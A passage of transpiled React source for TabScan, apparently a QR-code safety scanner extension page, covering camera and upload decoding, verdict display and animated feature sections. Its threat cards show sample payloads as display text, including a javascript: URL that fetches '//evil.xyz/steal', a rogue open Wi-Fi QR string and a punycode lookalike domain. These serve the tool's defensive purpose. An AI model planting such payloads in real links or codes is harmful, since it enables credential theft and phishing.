      const timeoutPromise = new Promise((resolve) => window.setTimeout(() => resolve({ ok: false }), 7000));
      const res = await Promise.race([bgPromise, timeoutPromise]);
      if (res.ok && "analysis" in res) {
        setCurrent(res.analysis);
        setRecent((prev) => [res.analysis, ...prev.filter((x) => x.id !== res.analysis.id)].slice(0, 6));
      }
      setStatus("Scan logged to TabScan history. Ready for next QR code.");
    } finally {
      setBusy(false);
    }
  }, []);

  const tickScan = (0, u0.useCallback)(async () => {
    if (inFlightRef.current) return;
    const vid = videoRef.current;
    const can = canvasRef.current;
    if (!vid || !can || vid.readyState < 2) return;
    const vw = vid.videoWidth;
    const vh = vid.videoHeight;
    if (!vw || !vh) return;
    inFlightRef.current = true;
    try {
      if (window.BarcodeDetector) {
        try {
          if (!detectorRef.current) detectorRef.current = new window.BarcodeDetector({ formats: ["qr_code"] });
          const val = (await detectorRef.current.detect(vid)).find((d) => d.rawValue)?.rawValue;
          if (val) {
            await handleDecoded(val);
            return;
          }
        } catch {
          // fallback to jsQR
        }
      }
      const targetW = Math.min(vw, 720);
      const scale = targetW / vw;
      const targetH = Math.round(vh * scale);
      can.width = targetW;
      can.height = targetH;
      const ctx = can.getContext("2d", { willReadFrequently: true });
      if (!ctx) return;
      ctx.drawImage(vid, 0, 0, targetW, targetH);
      const imgData = ctx.getImageData(0, 0, targetW, targetH);
      const hit = (0, fc.default)(imgData.data, targetW, targetH, { inversionAttempts: "attemptBoth" });
      if (hit?.data) await handleDecoded(hit.data);
    } finally {
      inFlightRef.current = false;
    }
  }, [handleDecoded]);

  const startCamera = (0, u0.useCallback)(async (mode = facing) => {
    stopCamera();
    setErrMsg(null);
    setStatus("Requesting camera permission...");
    if (!navigator.mediaDevices?.getUserMedia) {
      setErrMsg("Your browser does not support camera access here. Use Upload QR Image instead.");
      return;
    }
    try {
      const stream = await navigator.mediaDevices.getUserMedia({
        video: { facingMode: { ideal: mode }, width: { ideal: 1280 }, height: { ideal: 720 } },
        audio: false,
      });
      streamRef.current = stream;
      if (videoRef.current) {
        videoRef.current.srcObject = stream;
        await videoRef.current.play();
      }
      setCamLive(true);
      setStatus("Camera live — hold any QR code inside the frame.");
      intervalRef.current = window.setInterval(() => { tickScan(); }, 220);
    } catch (err) {
      const msg = err instanceof Error ? err.message : "Camera permission denied";
      setErrMsg(`Could not open camera (${msg}). Allow camera permission in your browser bar or upload a QR photo below.`);
      setStatus("Camera unavailable — you can still scan a QR photo.");
    }
  }, [tickScan, facing, stopCamera]);

  (0, u0.useEffect)(() => {
    startCamera("environment");
    return () => stopCamera();
  }, []);

  const flipCamera = () => {
    const next = facing === "environment" ? "user" : "environment";
    setFacing(next);
    startCamera(next);
  };

  const handleUpload = async (ev) => {
    const file = ev.target.files?.[0];
    if (!file) return;
    setErrMsg(null);
    setStatus("Scanning uploaded QR image...");
    const objUrl = URL.createObjectURL(file);
    try {
      const img = new Image();
      await new Promise((resolve, reject) => {
        img.onload = () => resolve();
        img.onerror = () => reject(new Error("Could not load image"));
        img.src = objUrl;
      });
      if (window.BarcodeDetector) {
        try {
          if (!detectorRef.current) detectorRef.current = new window.BarcodeDetector({ formats: ["qr_code"] });
          const val = (await detectorRef.current.detect(img)).find((d) => d.rawValue)?.rawValue;
          if (val) {
            lastScanRef.current = null;
            await handleDecoded(val);
            return;
          }
        } catch {
          // continue to jsQR
        }
      }
      const can = canvasRef.current || document.createElement("canvas");
      const iw = img.naturalWidth || img.width;
      const ih = img.naturalHeight || img.height;
      const maxDim = Math.max(iw, ih);
      const scale = maxDim < 240 ? 2 : Math.min(1, 1400 / maxDim);
      const rw = Math.max(1, Math.round(iw * scale));
      const rh = Math.max(1, Math.round(ih * scale));
      const pad = 16;
      can.width = rw + pad * 2;
      can.height = rh + pad * 2;
      const ctx = can.getContext("2d", { willReadFrequently: true });
      if (!ctx) throw new Error("Canvas unavailable");
      ctx.fillStyle = "#ffffff";
      ctx.fillRect(0, 0, can.width, can.height);
      if (scale > 1) ctx.imageSmoothingEnabled = false;
      ctx.drawImage(img, pad, pad, rw, rh);
      const imgData = ctx.getImageData(0, 0, can.width, can.height);
      let hit = (0, fc.default)(imgData.data, can.width, can.height, { inversionAttempts: "attemptBoth" });
      if (!hit?.data && iw >= 32 && ih >= 32) {
        can.width = iw;
        can.height = ih;
        ctx.drawImage(img, 0, 0, iw, ih);
        const rawData = ctx.getImageData(0, 0, iw, ih);
        hit = (0, fc.default)(rawData.data, iw, ih, { inversionAttempts: "attemptBoth" });
      }
      if (hit?.data) {
        lastScanRef.current = null;
        await handleDecoded(hit.data);
      } else {
        setErrMsg("No QR code found in that image. Try a clearer crop.");
        setStatus("Ready for another QR code.");
      }
    } catch (err) {
      setErrMsg(err instanceof Error ? err.message : "Image scan failed");
    } finally {
      URL.revokeObjectURL(objUrl);
      ev.target.value = "";
    }
  };

  const sendFeedback = async (label) => {
    if (!current) return;
    const res = await sendMsg({ type: "SUBMIT_FEEDBACK", payload: { analysis: current, label } });
    if (res.ok && "analysis" in res) {
      setCurrent(res.analysis);
      setFbToast(label === "confirmed_scam" ? "Saved to TabScan looping feedback model." : "Marked safe & trusted in TabScan.");
      window.setTimeout(() => setFbToast(null), 2600);
    }
  };

  const verdictLabel = current ? (current.verdict === "dangerous" ? "Unsafe" : current.verdict === "caution" ? "Suspicious" : "Safe") : null;
  const openTarget = getOpenableUrl(current);

  // MotionSites-style multi-layer parallax & scrollytelling state
  const [activeStage, setActiveStage] = (0, u0.useState)(0);
  const [isScrolled, setIsScrolled] = (0, u0.useState)(false);
  const progressRef = (0, u0.useRef)(null);
  const orb1Ref = (0, u0.useRef)(null);
  const orb2Ref = (0, u0.useRef)(null);
  const orb3Ref = (0, u0.useRef)(null);
  const gridRef = (0, u0.useRef)(null);
  const cueRef = (0, u0.useRef)(null);
  const heroLeftRef = (0, u0.useRef)(null);
  const heroRightRef = (0, u0.useRef)(null);
  const colARef = (0, u0.useRef)(null);
  const colBRef = (0, u0.useRef)(null);
  const marqueeTopRef = (0, u0.useRef)(null);
  const marqueeBotRef = (0, u0.useRef)(null);
  const finaleRef = (0, u0.useRef)(null);
  const scrollySectionRef = (0, u0.useRef)(null);
  const stepRefs = (0, u0.useRef)([]);
  const depthCardRefs = (0, u0.useRef)([]);
  const bentoRefs = (0, u0.useRef)([]);
  const pointerRef = (0, u0.useRef)({ x: 0, y: 0 });

  (0, u0.useEffect)(() => {
    const prefersReduced = window.matchMedia?.("(prefers-reduced-motion: reduce)")?.matches;
    let rafId = 0;

    const updateMotion = () => {
      rafId = 0;
      const y = window.scrollY || 0;
      const vh = window.innerHeight || 800;
      const docMax = Math.max(1, document.documentElement.scrollHeight - vh);
      const docProgress = Math.max(0, Math.min(1, y / docMax));

      setIsScrolled(y > 24);
      if (progressRef.current) {
        progressRef.current.style.setProperty("--scroll-progress", docProgress.toFixed(4));
      }
      if (prefersReduced) return;

      const px = pointerRef.current.x;
      const py = pointerRef.current.y;

      // 1. Multi-depth background orbs + grid parallax
      if (orb1Ref.current) orb1Ref.current.style.transform = `translate3d(${px * 18}px, ${y * -0.14 + py * 14}px, 0) scale(${1 + docProgress * 0.14})`;
      if (orb2Ref.current) orb2Ref.current.style.transform = `translate3d(${-px * 24}px, ${y * 0.18 - py * 16}px, 0) scale(${1 + (1 - docProgress) * 0.1})`;
      if (orb3Ref.current) orb3Ref.current.style.transform = `translate3d(${px * 14}px, ${y * -0.22}px, 0)`;
      if (gridRef.current) gridRef.current.style.transform = `translate3d(${px * 8}px, ${y * -0.08}px, 0)`;

      // 2. Hero panels subtle vertical depth + 3D mouse tilt
      if (heroLeftRef.current) {
        const heroLift = Math.min(28, y * 0.06);
        heroLeftRef.current.style.transform = `perspective(1200px) translate3d(0, ${-heroLift}px, 0) rotateX(${(-py * 2.2).toFixed(2)}deg) rotateY(${(px * 2.2).toFixed(2)}deg)`;
      }
      if (heroRightRef.current) {
        const heroDrop = Math.min(34, y * 0.09);
        heroRightRef.current.style.transform = `perspective(1200px) translate3d(0, ${heroDrop}px, 0) rotateX(${(-py * 2.2).toFixed(2)}deg) rotateY(${(px * 2.2).toFixed(2)}deg)`;
      }
      if (cueRef.current) {
        const cueFade = Math.max(0, 1 - y / 220);
        cueRef.current.style.opacity = cueFade.toFixed(3);
        cueRef.current.style.transform = `translate3d(0, ${Math.min(30, y * 0.25)}px, 0)`;
      }

      // 3. Sticky Scrollytelling active step tracker
      let bestIdx = 0;
      let bestDist = Infinity;
      stepRefs.current.forEach((el, idx) => {
        if (!el) return;
        const rect = el.getBoundingClientRect();
        const dist = Math.abs(rect.top + rect.height * 0.4 - vh * 0.48);
        if (dist < bestDist) {
          bestDist = dist;
          bestIdx = idx;
        }
      });
      setActiveStage((prev) => (prev === bestIdx ? prev : bestIdx));

      // 4. Staggered opposing vertical column parallax + 3D card depth reveal
      if (colARef.current && colBRef.current) {
        const colRect = colARef.current.getBoundingClientRect();
        const rel = (vh * 0.5 - colRect.top) / vh;
        const clamped = Math.max(-1.2, Math.min(1.2, rel));
        colARef.current.style.transform = `translate3d(0, ${(clamped * -18).toFixed(1)}px, 0)`;
        colBRef.current.style.transform = `translate3d(0, ${(clamped * 24).toFixed(1)}px, 0)`;
      }
      depthCardRefs.current.forEach((el) => {
        if (!el) return;
        const r = el.getBoundingClientRect();
        const enter = Math.max(0, Math.min(1, (vh - r.top) / (vh * 0.72)));
        const tiltX = (1 - enter) * 8;
        const ty = (1 - enter) * 26;
        el.style.opacity = (0.35 + enter * 0.65).toFixed(3);
        el.style.transform = `perspective(900px) translate3d(0, ${ty.toFixed(1)}px, 0) rotateX(${tiltX.toFixed(2)}deg) scale(${(0.95 + enter * 0.05).toFixed(3)})`;
      });

      // 5. Opposing horizontal scroll-scrubbed marquee tracks + bento lift
      if (marqueeTopRef.current && marqueeBotRef.current) {
        const mr = marqueeTopRef.current.getBoundingClientRect();
        const mp = Math.max(0, Math.min(1, (vh - mr.top) / (vh + mr.height + 240)));
        marqueeTopRef.current.style.transform = `translate3d(${(-mp * 220).toFixed(1)}px, 0, 0)`;
        marqueeBotRef.current.style.transform = `translate3d(${(-220 + mp * 220).toFixed(1)}px, 0, 0)`;
      }
      bentoRefs.current.forEach((el, idx) => {
        if (!el) return;
        const r = el.getBoundingClientRect();
        const enter = Math.max(0, Math.min(1, (vh - r.top) / (vh * 0.78)));
        const speedOffset = (idx - 1) * (1 - enter) * 18;
        el.style.opacity = (0.3 + enter * 0.7).toFixed(3);
        el.style.transform = `translate3d(0, ${((1 - enter) * 28 + speedOffset).toFixed(1)}px, 0) scale(${(0.94 + enter * 0.06).toFixed(3)})`;
      });

      // 6. Bottom finale scale-up & parallax arrival
      if (finaleRef.current) {
        const r = finaleRef.current.getBoundingClientRect();
        const enter = Math.max(0, Math.min(1, (vh - r.top) / (vh * 0.75)));
        finaleRef.current.style.opacity = (0.4 + enter * 0.6).toFixed(3);
        finaleRef.current.style.transform = `translate3d(0, ${((1 - enter) * 32).toFixed(1)}px, 0) scale(${(0.92 + enter * 0.08).toFixed(3)})`;
      }
    };

    const schedule = () => {
      if (!rafId) rafId = window.requestAnimationFrame(updateMotion);
    };
    const onPointerMove = (ev) => {
      pointerRef.current = {
        x: (ev.clientX / (window.innerWidth || 1) - 0.5) * 2,
        y: (ev.clientY / (window.innerHeight || 1) - 0.5) * 2,
      };
      schedule();
    };

    updateMotion();
    window.addEventListener("scroll", schedule, { passive: true });
    window.addEventListener("resize", schedule, { passive: true });
    window.addEventListener("pointermove", onPointerMove, { passive: true });
    return () => {
      if (rafId) window.cancelAnimationFrame(rafId);
      window.removeEventListener("scroll", schedule);
      window.removeEventListener("resize", schedule);
      window.removeEventListener("pointermove", onPointerMove);
    };
  }, []);

  const SCROLLY_STAGES = [
    {
      step: "Stage 01 · Decode",
      score: 99,
      verdict: "safe",
      verdictText: "Matrix Decoded",
      title: "Instant On-Device QR Extraction",
      desc: "TabScan reads QR codes from live camera frames, uploaded screenshots, SVG vectors, and Canvas elements with 16px quiet-zone normalization and dark-mode inversion.",
      signals: ["BarcodeDetector API", "jsQR Fallback", "Inverted QR Ready", "Zero Cloud Upload"],
    },
    {
      step: "Stage 02 · Unwrap",
      score: 64,
      verdict: "caution",
      verdictText: "Redirect Traced",
      title: "Hidden Shortener & Deep-Link Trace",
      desc: "Before you trust a link, TabScan resolves shorteners, meta-refresh hops, and embedded query redirects (?next=, ?url=) to expose the true destination.",
      signals: ["HEAD/GET Expansion", "70+ Shorteners", "Embedded Redirects", "Bare-Domain TLD Parse"],
    },
    {
      step: "Stage 03 · Classify",
      score: 14,
      verdict: "dangerous",
      verdictText: "Phish Blocked",
      title: "TabScan-ML-v3.0 Multi-Signal Scoring",
      desc: "Evaluates 25+ lexical entropy, brand impersonation, Punycode IDN, multi-tenant hosting (github.io, vercel.app, forms.gle), and URLhaus threat signals locally.",
      signals: ["Brand Lookalike Guard", "Multi-Tenant Check", "Punycode / @ Mask", "URLhaus Live Intel"],
    },
    {
      step: "Stage 04 · Adapt",
      score: 8,
      verdict: "dangerous",
      verdictText: "99% Repeat Match",
      title: "Continuous Looping Feedback ML",
      desc: "Every QR and link seen while surfing trains TabScan's online weights and structural fingerprint memory—flagging brand-new burner domains automatically.",
      signals: ["Online SGD Weights", "600 Threat Templates", "Subdomain Isolation", "500 MB Local Vault"],
    },
  ];
  const curStage = SCROLLY_STAGES[activeStage] || SCROLLY_STAGES[0];

  const THREAT_CARDS_COL_A = [
    {
      tag: "danger",
      label: "Multi-Tenant Abuse",
      title: "Shared Hosting Phishing QRs",
      body: "Catches fake brand logins hosted on github.io, vercel.app, netlify.app, pages.dev, or forms.gle without flagging legitimate developer portfolios.",
      sample: "https://paypal-verify.github.io/login",
    },
    {
      tag: "warn",
      label: "QR Trap Vectors",
      title: "Rogue Wi-Fi & UPI / SMS Lures",
      body: "Inspects non-URL QR payloads including open hotspot evil twins, pre-filled OTP SMS triggers, and urgent KYC/refund payment requests.",
      sample: "WIFI:T:nopass;S:Free_Airport_WiFi;;",
    },
    {
      tag: "danger",
      label: "Network Trickery",
      title: "LAN IP & Credential '@' Masking",
      body: "Flags hidden local network IP portals (192.168.x.x) and deceptive @ authority URLs that redirect browsers away from the visible domain.",
      sample: "http://192.168.1.50/login",
    },
  ];

  const THREAT_CARDS_COL_B = [
    {
      tag: "danger",
      label: "Brand Impersonation",
      title: "Lookalikes, Typosquats & Punycode",
      body: "Detects concatenated brand lures (paypalsecure.com, appleverify.com), leetspeak (g00gle), and internationalized homograph domains.",
      sample: "https://xn--pple-43d.com/unlock",
    },
    {
      tag: "sky",
      label: "Executable Guard",
      title: "Script Schemes & Binary Payloads",
      body: "Blocks javascript:, data:, vbscript:, and direct executable downloads (.exe, .apk, .msi, .ps1) hidden behind QR codes.",
      sample: "javascript:fetch('//evil.xyz/steal')",
    },
    {
      tag: "warn",
      label: "Looping Feedback",
      title: "Burner-Domain Clone Recognition",
      body: "Even when attackers spin up a brand-new domain, TabScan matches path structures, query keys, and trigrams against past scams.",
      sample: "99% Structural Match · Repeat Scam",
    },
  ];

  const MARQUEE_ROW_1 = [
    "Brand Typosquat Detection",
    "Multi-Tenant Platform Guard",
    "16px Quiet-Zone QR Decode",
    "Dark-Mode Inverted QRs",
    "Punycode / IDN Homographs",
    "Shortener Hop Expansion",
    "Embedded Redirect Inspection",
    "Open-Tab Guard",
  ];
  const MARQUEE_ROW_2 = [
    "UPI & Crypto Payment Check",
    "Rogue Wi-Fi Evil Twin",
    "SMS & OTP Lure Detection",
    "Continuous Looping ML",
    "URLhaus Live Threat Feed",
    "NVIDIA NIM Plain-English AI",
    "500 MB IndexedDB Vault",
    "ZIP & JSON Local Export",
  ];

  return (0, jsx.jsxs)(jsx.Fragment, {
    children: [
      (0, jsx.jsx)("div", { ref: progressRef, className: "scroll-progress-bar", "aria-hidden": "true" }),
      (0, jsx.jsxs)("div", {
        className: "parallax-backdrop",
        "aria-hidden": "true",
        children: [
          (0, jsx.jsx)("div", { ref: gridRef, className: "px-grid-layer" }),
          (0, jsx.jsx)("div", { ref: orb1Ref, className: "px-orb px-orb-1" }),
          (0, jsx.jsx)("div", { ref: orb2Ref, className: "px-orb px-orb-2" }),
          (0, jsx.jsx)("div", { ref: orb3Ref, className: "px-orb px-orb-3" }),
        ],
      }),
      (0, jsx.jsxs)("div", {
        className: "scanner-shell",
        children: [
          (0, jsx.jsxs)("header", {
            className: `scanner-top ${isScrolled ? "is-scrolled" : ""}`,
            children: [
          (0, jsx.jsxs)("div", {
            className: "brand-row",
            children: [
              (0, jsx.jsx)("img", { src: "icons/icon-48.png", alt: "TabScan" }),
              (0, jsx.jsxs)("div", {
                children: [
                  (0, jsx.jsx)("div", { className: "brand-title", children: "TabScan Live Camera QR Scanner" }),
                  (0, jsx.jsx)("div", { className: "brand-sub", children: "Hold any physical or on-screen QR code in front of your camera to check if it is Safe, Suspicious, or Unsafe." }),
                ],
              }),
            ],
          }),
          (0, jsx.jsxs)("div", {
            className: "top-actions",
            children: [
              camLive
                ? (0, jsx.jsxs)(jsx.Fragment, {
                    children: [
                      (0, jsx.jsx)("button", { type: "button", className: "btn", onClick: flipCamera, children: "Flip Camera" }),
                      (0, jsx.jsx)("button", { type: "button", className: "btn", onClick: stopCamera, children: "Stop Camera" }),
                    ],
                  })
                : (0, jsx.jsx)("button", { type: "button", className: "btn primary", onClick: () => void startCamera(facing), children: "Start Camera" }),
              (0, jsx.jsxs)("label", {
                className: "btn",
                style: { display: "inline-flex", alignItems: "center" },
                children: [
                  "Upload QR Photo",
                  (0, jsx.jsx)("input", { type: "file", accept: "image/*", onChange: (ev) => void handleUpload(ev), style: { display: "none" } }),
                ],
              }),
            ],
          }),
        ],
      }),
      (0, jsx.jsxs)("div", {
        className: "scanner-grid",
        children: [
          (0, jsx.jsxs)("section", {
            ref: heroLeftRef,
            className: "glass-panel hero-tilt-panel",
            children: [
              (0, jsx.jsxs)("div", {
                className: "viewport-wrap",
                children: [
                  (0, jsx.jsx)("video", { ref: videoRef, playsInline: true, muted: true, style: { display: camLive ? "block" : "none" } }),
                  camLive
                    ? (0, jsx.jsx)("div", { className: "reticle", children: (0, jsx.jsx)("div", { className: "scan-beam" }) })
                    : (0, jsx.jsxs)("div", {
                        className: "cam-placeholder",
                        children: [
                          (0, jsx.jsx)("strong", { children: "Camera Paused" }),
                          (0, jsx.jsx)("p", { children: errMsg || "Click Start Camera to scan QR codes live from your webcam or phone camera, or upload a QR image." }),
                          (0, jsx.jsx)("button", { type: "button", className: "btn primary", onClick: () => void startCamera(facing), children: "Open Camera" }),
                        ],
                      }),
                ],
              }),
              (0, jsx.jsx)("canvas", { ref: canvasRef, style: { display: "none" } }),
              (0, jsx.jsxs)("div", {
                className: "status-bar",
                children: [
                  (0, jsx.jsx)("span", { children: busy ? "Analyzing QR code..." : status }),
                  (0, jsx.jsx)("strong", { children: camLive ? "LIVE" : "IDLE" }),
                ],
              }),
              errMsg && (0, jsx.jsxs)("div", {
                className: "reason-item",
                style: { color: "#be123c" },
                children: [(0, jsx.jsx)("strong", { children: "Camera Notice" }), errMsg],
              }),
            ],
          }),
          (0, jsx.jsxs)("section", {
            ref: heroRightRef,
            className: "glass-panel hero-tilt-panel",
            children: [
              current && verdictLabel
                ? (0, jsx.jsxs)("div", {
                    className: `verdict-card ${current.verdict}`,
                    children: [
                      (0, jsx.jsxs)("div", {
                        className: "verdict-head",
                        children: [
                          (0, jsx.jsx)("span", { className: `verdict-pill ${current.verdict}`, children: verdictLabel }),
                          (0, jsx.jsxs)("span", {
                            className: "score-pill",
                            children: ["Trust ", current.score, "/100", current.mlAssessment ? ` · ML Risk ${current.mlAssessment.scamProbability}%` : ""],
                          }),
                        ],
                      }),
                      (0, jsx.jsx)("div", { style: { fontWeight: 800, fontSize: "16px", fontFamily: "var(--font-display)" }, children: current.headline }),
                      current.simpleSummary && (0, jsx.jsxs)("div", {
                        className: "summary-box",
                        children: [
                          (0, jsx.jsx)("div", { className: "summary-badge", children: current.summaryProvider === "nvidia_ai" ? `NVIDIA AI Summary (${current.summaryModel || "NIM"})` : "In Simple Words" }),
                          current.simpleSummary,
                        ],
                      }),
                      (0, jsx.jsxs)("div", {
                        className: "payload-mono",
                        children: [
                          (0, jsx.jsxs)("div", { style: { fontSize: "10px", fontWeight: 700, color: "#64748b", textTransform: "uppercase", marginBottom: "3px" }, children: ["Decoded ", current.payload.label] }),
                          current.payload.url || current.rawContent,
                        ],
                      }),
                      current.repeatScamMatch?.matched && (0, jsx.jsxs)("div", {
                        className: "reason-item",
                        style: { background: "rgba(254, 226, 226, 0.9)", color: "#881337" },
                        children: [
                          (0, jsx.jsxs)("strong", { children: ["Looping Feedback Match (", current.repeatScamMatch.similarity, "%)"] }),
                          current.repeatScamMatch.explanation,
                        ],
                      }),
                      current.reasons.slice(0, 2).map((r) =>
                        (0, jsx.jsxs)("div", { className: "reason-item", children: [(0, jsx.jsx)("strong", { children: r.title }), r.detail] }, r.code)
                      ),
                      (0, jsx.jsxs)("div", {
                        className: "top-actions",
                        style: { marginTop: "4px" },
                        children: [
                          (0, jsx.jsx)("button", {
                            type: "button",
                            className: `btn ${current.verdict === "dangerous" ? "danger" : "primary"}`,
                            disabled: !openTarget,
                            title: openTarget ? `Open ${openTarget} in a new browser tab` : "No web link inside this QR payload",
                            onClick: () => openScanInTab(current),
                            children: !openTarget
                              ? "No URL to Open"
                              : current.verdict === "dangerous"
                              ? "Open (Unsafe)"
                              : current.verdict === "caution"
                              ? "Open with Caution"
                              : "Open in New Tab",
                          }),
                          (0, jsx.jsx)("button", { type: "button", className: "btn", onClick: () => void sendFeedback("confirmed_scam"), children: "Flag Scam" }),
                          current.verdict !== "safe" && (0, jsx.jsx)("button", { type: "button", className: "btn safe", onClick: () => void sendFeedback("false_positive"), children: "Mark Safe" }),
                        ],
                      }),
                      fbToast && (0, jsx.jsx)("div", { style: { fontSize: "12px", color: "var(--sky-deep)", fontWeight: 700 }, children: fbToast }),
                    ],
                  })
                : (0, jsx.jsxs)("div", {
                    className: "verdict-card safe",
                    style: { textAlign: "center", padding: "34px 18px" },
                    children: [
                      (0, jsx.jsx)("div", { style: { fontWeight: 800, fontSize: "16px", fontFamily: "var(--font-display)" }, children: "Waiting for a QR Code..." }),
                      (0, jsx.jsxs)("p", {
                        style: { fontSize: "13px", color: "#475569", lineHeight: 1.55 },
                        children: [
                          "Point your camera at any QR code (on a phone screen, poster, payment standee, or package). TabScan will decode it automatically, classify it as ",
                          (0, jsx.jsx)("strong", { children: "Safe" }),
                          ", ",
                          (0, jsx.jsx)("strong", { children: "Suspicious" }),
                          ", or ",
                          (0, jsx.jsx)("strong", { children: "Unsafe" }),
                          ", explain it in simple words, and log it to your local history.",
                        ],
                      }),
                    ],
                  }),
              recent.length > 0 && (0, jsx.jsxs)("div", {
                className: "recent-list",
                children: [
                  (0, jsx.jsx)("div", { style: { fontSize: "11px", fontWeight: 800, textTransform: "uppercase", letterSpacing: "0.05em", color: "#64748b" }, children: "Scanned This Session" }),
                  recent.map((item) => {
                    const rowOpen = getOpenableUrl(item);
                    return (0, jsx.jsxs)(
                      "div",
                      {
                        className: "recent-row",
                        style: { cursor: "pointer" },
                        onClick: () => setCurrent(item),
                        children: [
                          (0, jsx.jsx)("span", { className: "recent-target", children: item.displayTarget }),
                          (0, jsx.jsxs)("div", {
                            className: "recent-actions",
                            children: [
                              rowOpen && (0, jsx.jsx)("button", {
                                type: "button",
                                className: "btn-xs",
                                onClick: (ev) => {
                                  ev.stopPropagation();
                                  openScanInTab(item);
                                },
                                children: "Open",
                              }),
                              (0, jsx.jsx)("span", {
                                className: `verdict-pill ${item.verdict}`,
                                children: item.verdict === "dangerous" ? "Unsafe" : item.verdict === "caution" ? "Suspicious" : "Safe",
                              }),
                            ],
                          }),
                        ],
                      },
                      item.id
                    );
                  }),
                ],
              }),
            ],
          }),
        ],
      }),
          (0, jsx.jsx)("div", {
            ref: cueRef,
            className: "scroll-cue-wrap",
            children: (0, jsx.jsxs)("button", {
              type: "button",
              className: "scroll-cue-btn",
              onClick: () => scrollySectionRef.current?.scrollIntoView({ behavior: "smooth" }),
              children: [(0, jsx.jsx)("span", { className: "scroll-cue-dot" }), "Scroll to Explore TabScan Architecture ↓"],
            }),
          }),

          (0, jsx.jsxs)("section", {
            ref: scrollySectionRef,
            className: "motion-section",
            children: [
              (0, jsx.jsx)("span", { className: "section-eyebrow", children: "Pinned Scrollytelling · TabScan-ML-v3.0" }),
              (0, jsx.jsx)("h2", { className: "section-heading", children: "Four real-time layers between a QR code and your browser." }),
              (0, jsx.jsx)("p", { className: "section-lead", children: "Scroll through the pipeline below to watch how TabScan decodes, unwraps, scores, and continuously learns from every QR code and link it encounters." }),
              (0, jsx.jsxs)("div", {
                className: "scrolly-stage",
                children: [
                  (0, jsx.jsxs)("aside", {
                    className: "scrolly-sticky",
                    children: [
                      (0, jsx.jsx)("div", {
                        className: "scrolly-orb",
                        style: { transform: `translate3d(${-activeStage * 22}px, ${activeStage * 18}px, 0)` },
                      }),
                      (0, jsx.jsx)("span", { className: "scrolly-step-badge", children: curStage.step }),
                      (0, jsx.jsxs)("div", {
                        className: "scrolly-meter-wrap",
                        children: [
                          (0, jsx.jsx)("div", { className: "scrolly-score", children: curStage.score }),
                          (0, jsx.jsx)("span", { className: `scrolly-verdict-tag ${curStage.verdict}`, children: curStage.verdictText }),
                        ],
                      }),
                      (0, jsx.jsx)("div", {
                        className: "scrolly-bar-track",
                        children: (0, jsx.jsx)("div", {
                          className: "scrolly-bar-fill",
                          style: { width: `${Math.max(8, curStage.score)}%` },
                        }),
                      }),
                      (0, jsx.jsx)("div", { className: "scrolly-stage-title", children: curStage.title }),
                      (0, jsx.jsx)("p", { className: "scrolly-stage-desc", children: curStage.desc }),
                      (0, jsx.jsx)("div", {
                        className: "scrolly-signal-chips",
                        children: curStage.signals.map((sig) =>
                          (0, jsx.jsx)("span", { className: "scrolly-signal-chip", children: sig }, sig)
                        ),
                      }),
                    ],
                  }),
                  (0, jsx.jsx)("div", {
                    className: "scrolly-steps-col",
                    children: SCROLLY_STAGES.map((st, idx) =>
                      (0, jsx.jsxs)(
                        "article",
                        {
                          ref: (el) => { stepRefs.current[idx] = el; },
                          className: `scrolly-step-card ${activeStage === idx ? "active" : ""}`,
                          children: [
                            (0, jsx.jsx)("div", { className: "step-num", children: st.step }),
                            (0, jsx.jsx)("h3", { className: "step-title", children: st.title }),
                            (0, jsx.jsx)("p", { className: "step-body", children: st.desc }),
                          ],
                        },
                        st.step
                      )
                    ),
                  }),
                ],
              }),
            ],
          }),

          (0, jsx.jsxs)("section", {
            className: "motion-section",
            children: [
              (0, jsx.jsx)("span", { className: "section-eyebrow", children: "Multi-Layer Depth Parallax" }),
              (0, jsx.jsx)("h2", { className: "section-heading", children: "Built to catch modern quishing & AI-generated traps." }),
              (0, jsx.jsxs)("div", {
                className: "parallax-columns",
                children: [
                  (0, jsx.jsx)("div", {
                    ref: colARef,
                    className: "parallax-col",
                    children: THREAT_CARDS_COL_A.map((c, i) =>
                      (0, jsx.jsxs)(
                        "div",
                        {
                          ref: (el) => { depthCardRefs.current[i] = el; },
                          className: "threat-depth-card",
                          children: [
                            (0, jsx.jsx)("span", { className: `threat-tag ${c.tag}`, children: c.label }),
                            (0, jsx.jsx)("h3", { children: c.title }),
                            (0, jsx.jsx)("p", { children: c.body }),
                            (0, jsx.jsx)("div", { className: "threat-sample", children: c.sample }),
                          ],
                        },
                        c.title
                      )
                    ),
                  }),
                  (0, jsx.jsx)("div", {
                    ref: colBRef,
                    className: "parallax-col",
                    children: THREAT_CARDS_COL_B.map((c, i) =>
                      (0, jsx.jsxs)(
                        "div",
                        {
                          ref: (el) => { depthCardRefs.current[THREAT_CARDS_COL_A.length + i] = el; },
                          className: "threat-depth-card",
                          children: [
                            (0, jsx.jsx)("span", { className: `threat-tag ${c.tag}`, children: c.label }),
                            (0, jsx.jsx)("h3", { children: c.title }),
                            (0, jsx.jsx)("p", { children: c.body }),
                            (0, jsx.jsx)("div", { className: "threat-sample", children: c.sample }),
                          ],
                        },
                        c.title
                      )
                    ),
                  }),
                ],
              }),
            ],
          }),

          (0, jsx.jsxs)("section", {
            className: "motion-section",
            children: [
              (0, jsx.jsx)("span", { className: "section-eyebrow", children: "Scroll-Scrubbed Telemetry" }),
              (0, jsx.jsx)("h2", { className: "section-heading", children: "25+ signals & continuous on-device learning." }),
              (0, jsx.jsxs)("div", {
                className: "marquee-viewport",
                children: [
                  (0, jsx.jsx)("div", {
                    ref: marqueeTopRef,
                    className: "marquee-track",
                    children: [...MARQUEE_ROW_1, ...MARQUEE_ROW_1].map((txt, idx) =>
                      (0, jsx.jsx)("span", { className: "marquee-pill", children: txt }, `m1-${idx}`)
                    ),
                  }),
                  (0, jsx.jsx)("div", {
                    ref: marqueeBotRef,
                    className: "marquee-track",
                    children: [...MARQUEE_ROW_2, ...MARQUEE_ROW_2].map((txt, idx) =>
                      (0, jsx.jsx)("span", { className: "marquee-pill", children: txt }, `m2-${idx}`)
                    ),
                  }),
                ],
              }),
              (0, jsx.jsxs)("div", {
                className: "bento-grid",
                children: [
                  (0, jsx.jsxs)("div", {
                    ref: (el) => { bentoRefs.current[0] = el; },
                    className: "bento-card",
                    children: [
                      (0, jsx.jsx)("div", { className: "bento-metric", children: "100%" }),
                      (0, jsx.jsx)("div", { className: "bento-title", children: "Local-First Privacy" }),
                      (0, jsx.jsx)("p", { className: "bento-desc", children: "QR decoding, ML classification, and feedback learning run locally in your browser with a 500 MB IndexedDB vault." }),
                    ],
                  }),
                  (0, jsx.jsxs)("div", {
                    ref: (el) => { bentoRefs.current[1] = el; },
                    className: "bento-card",
                    children: [
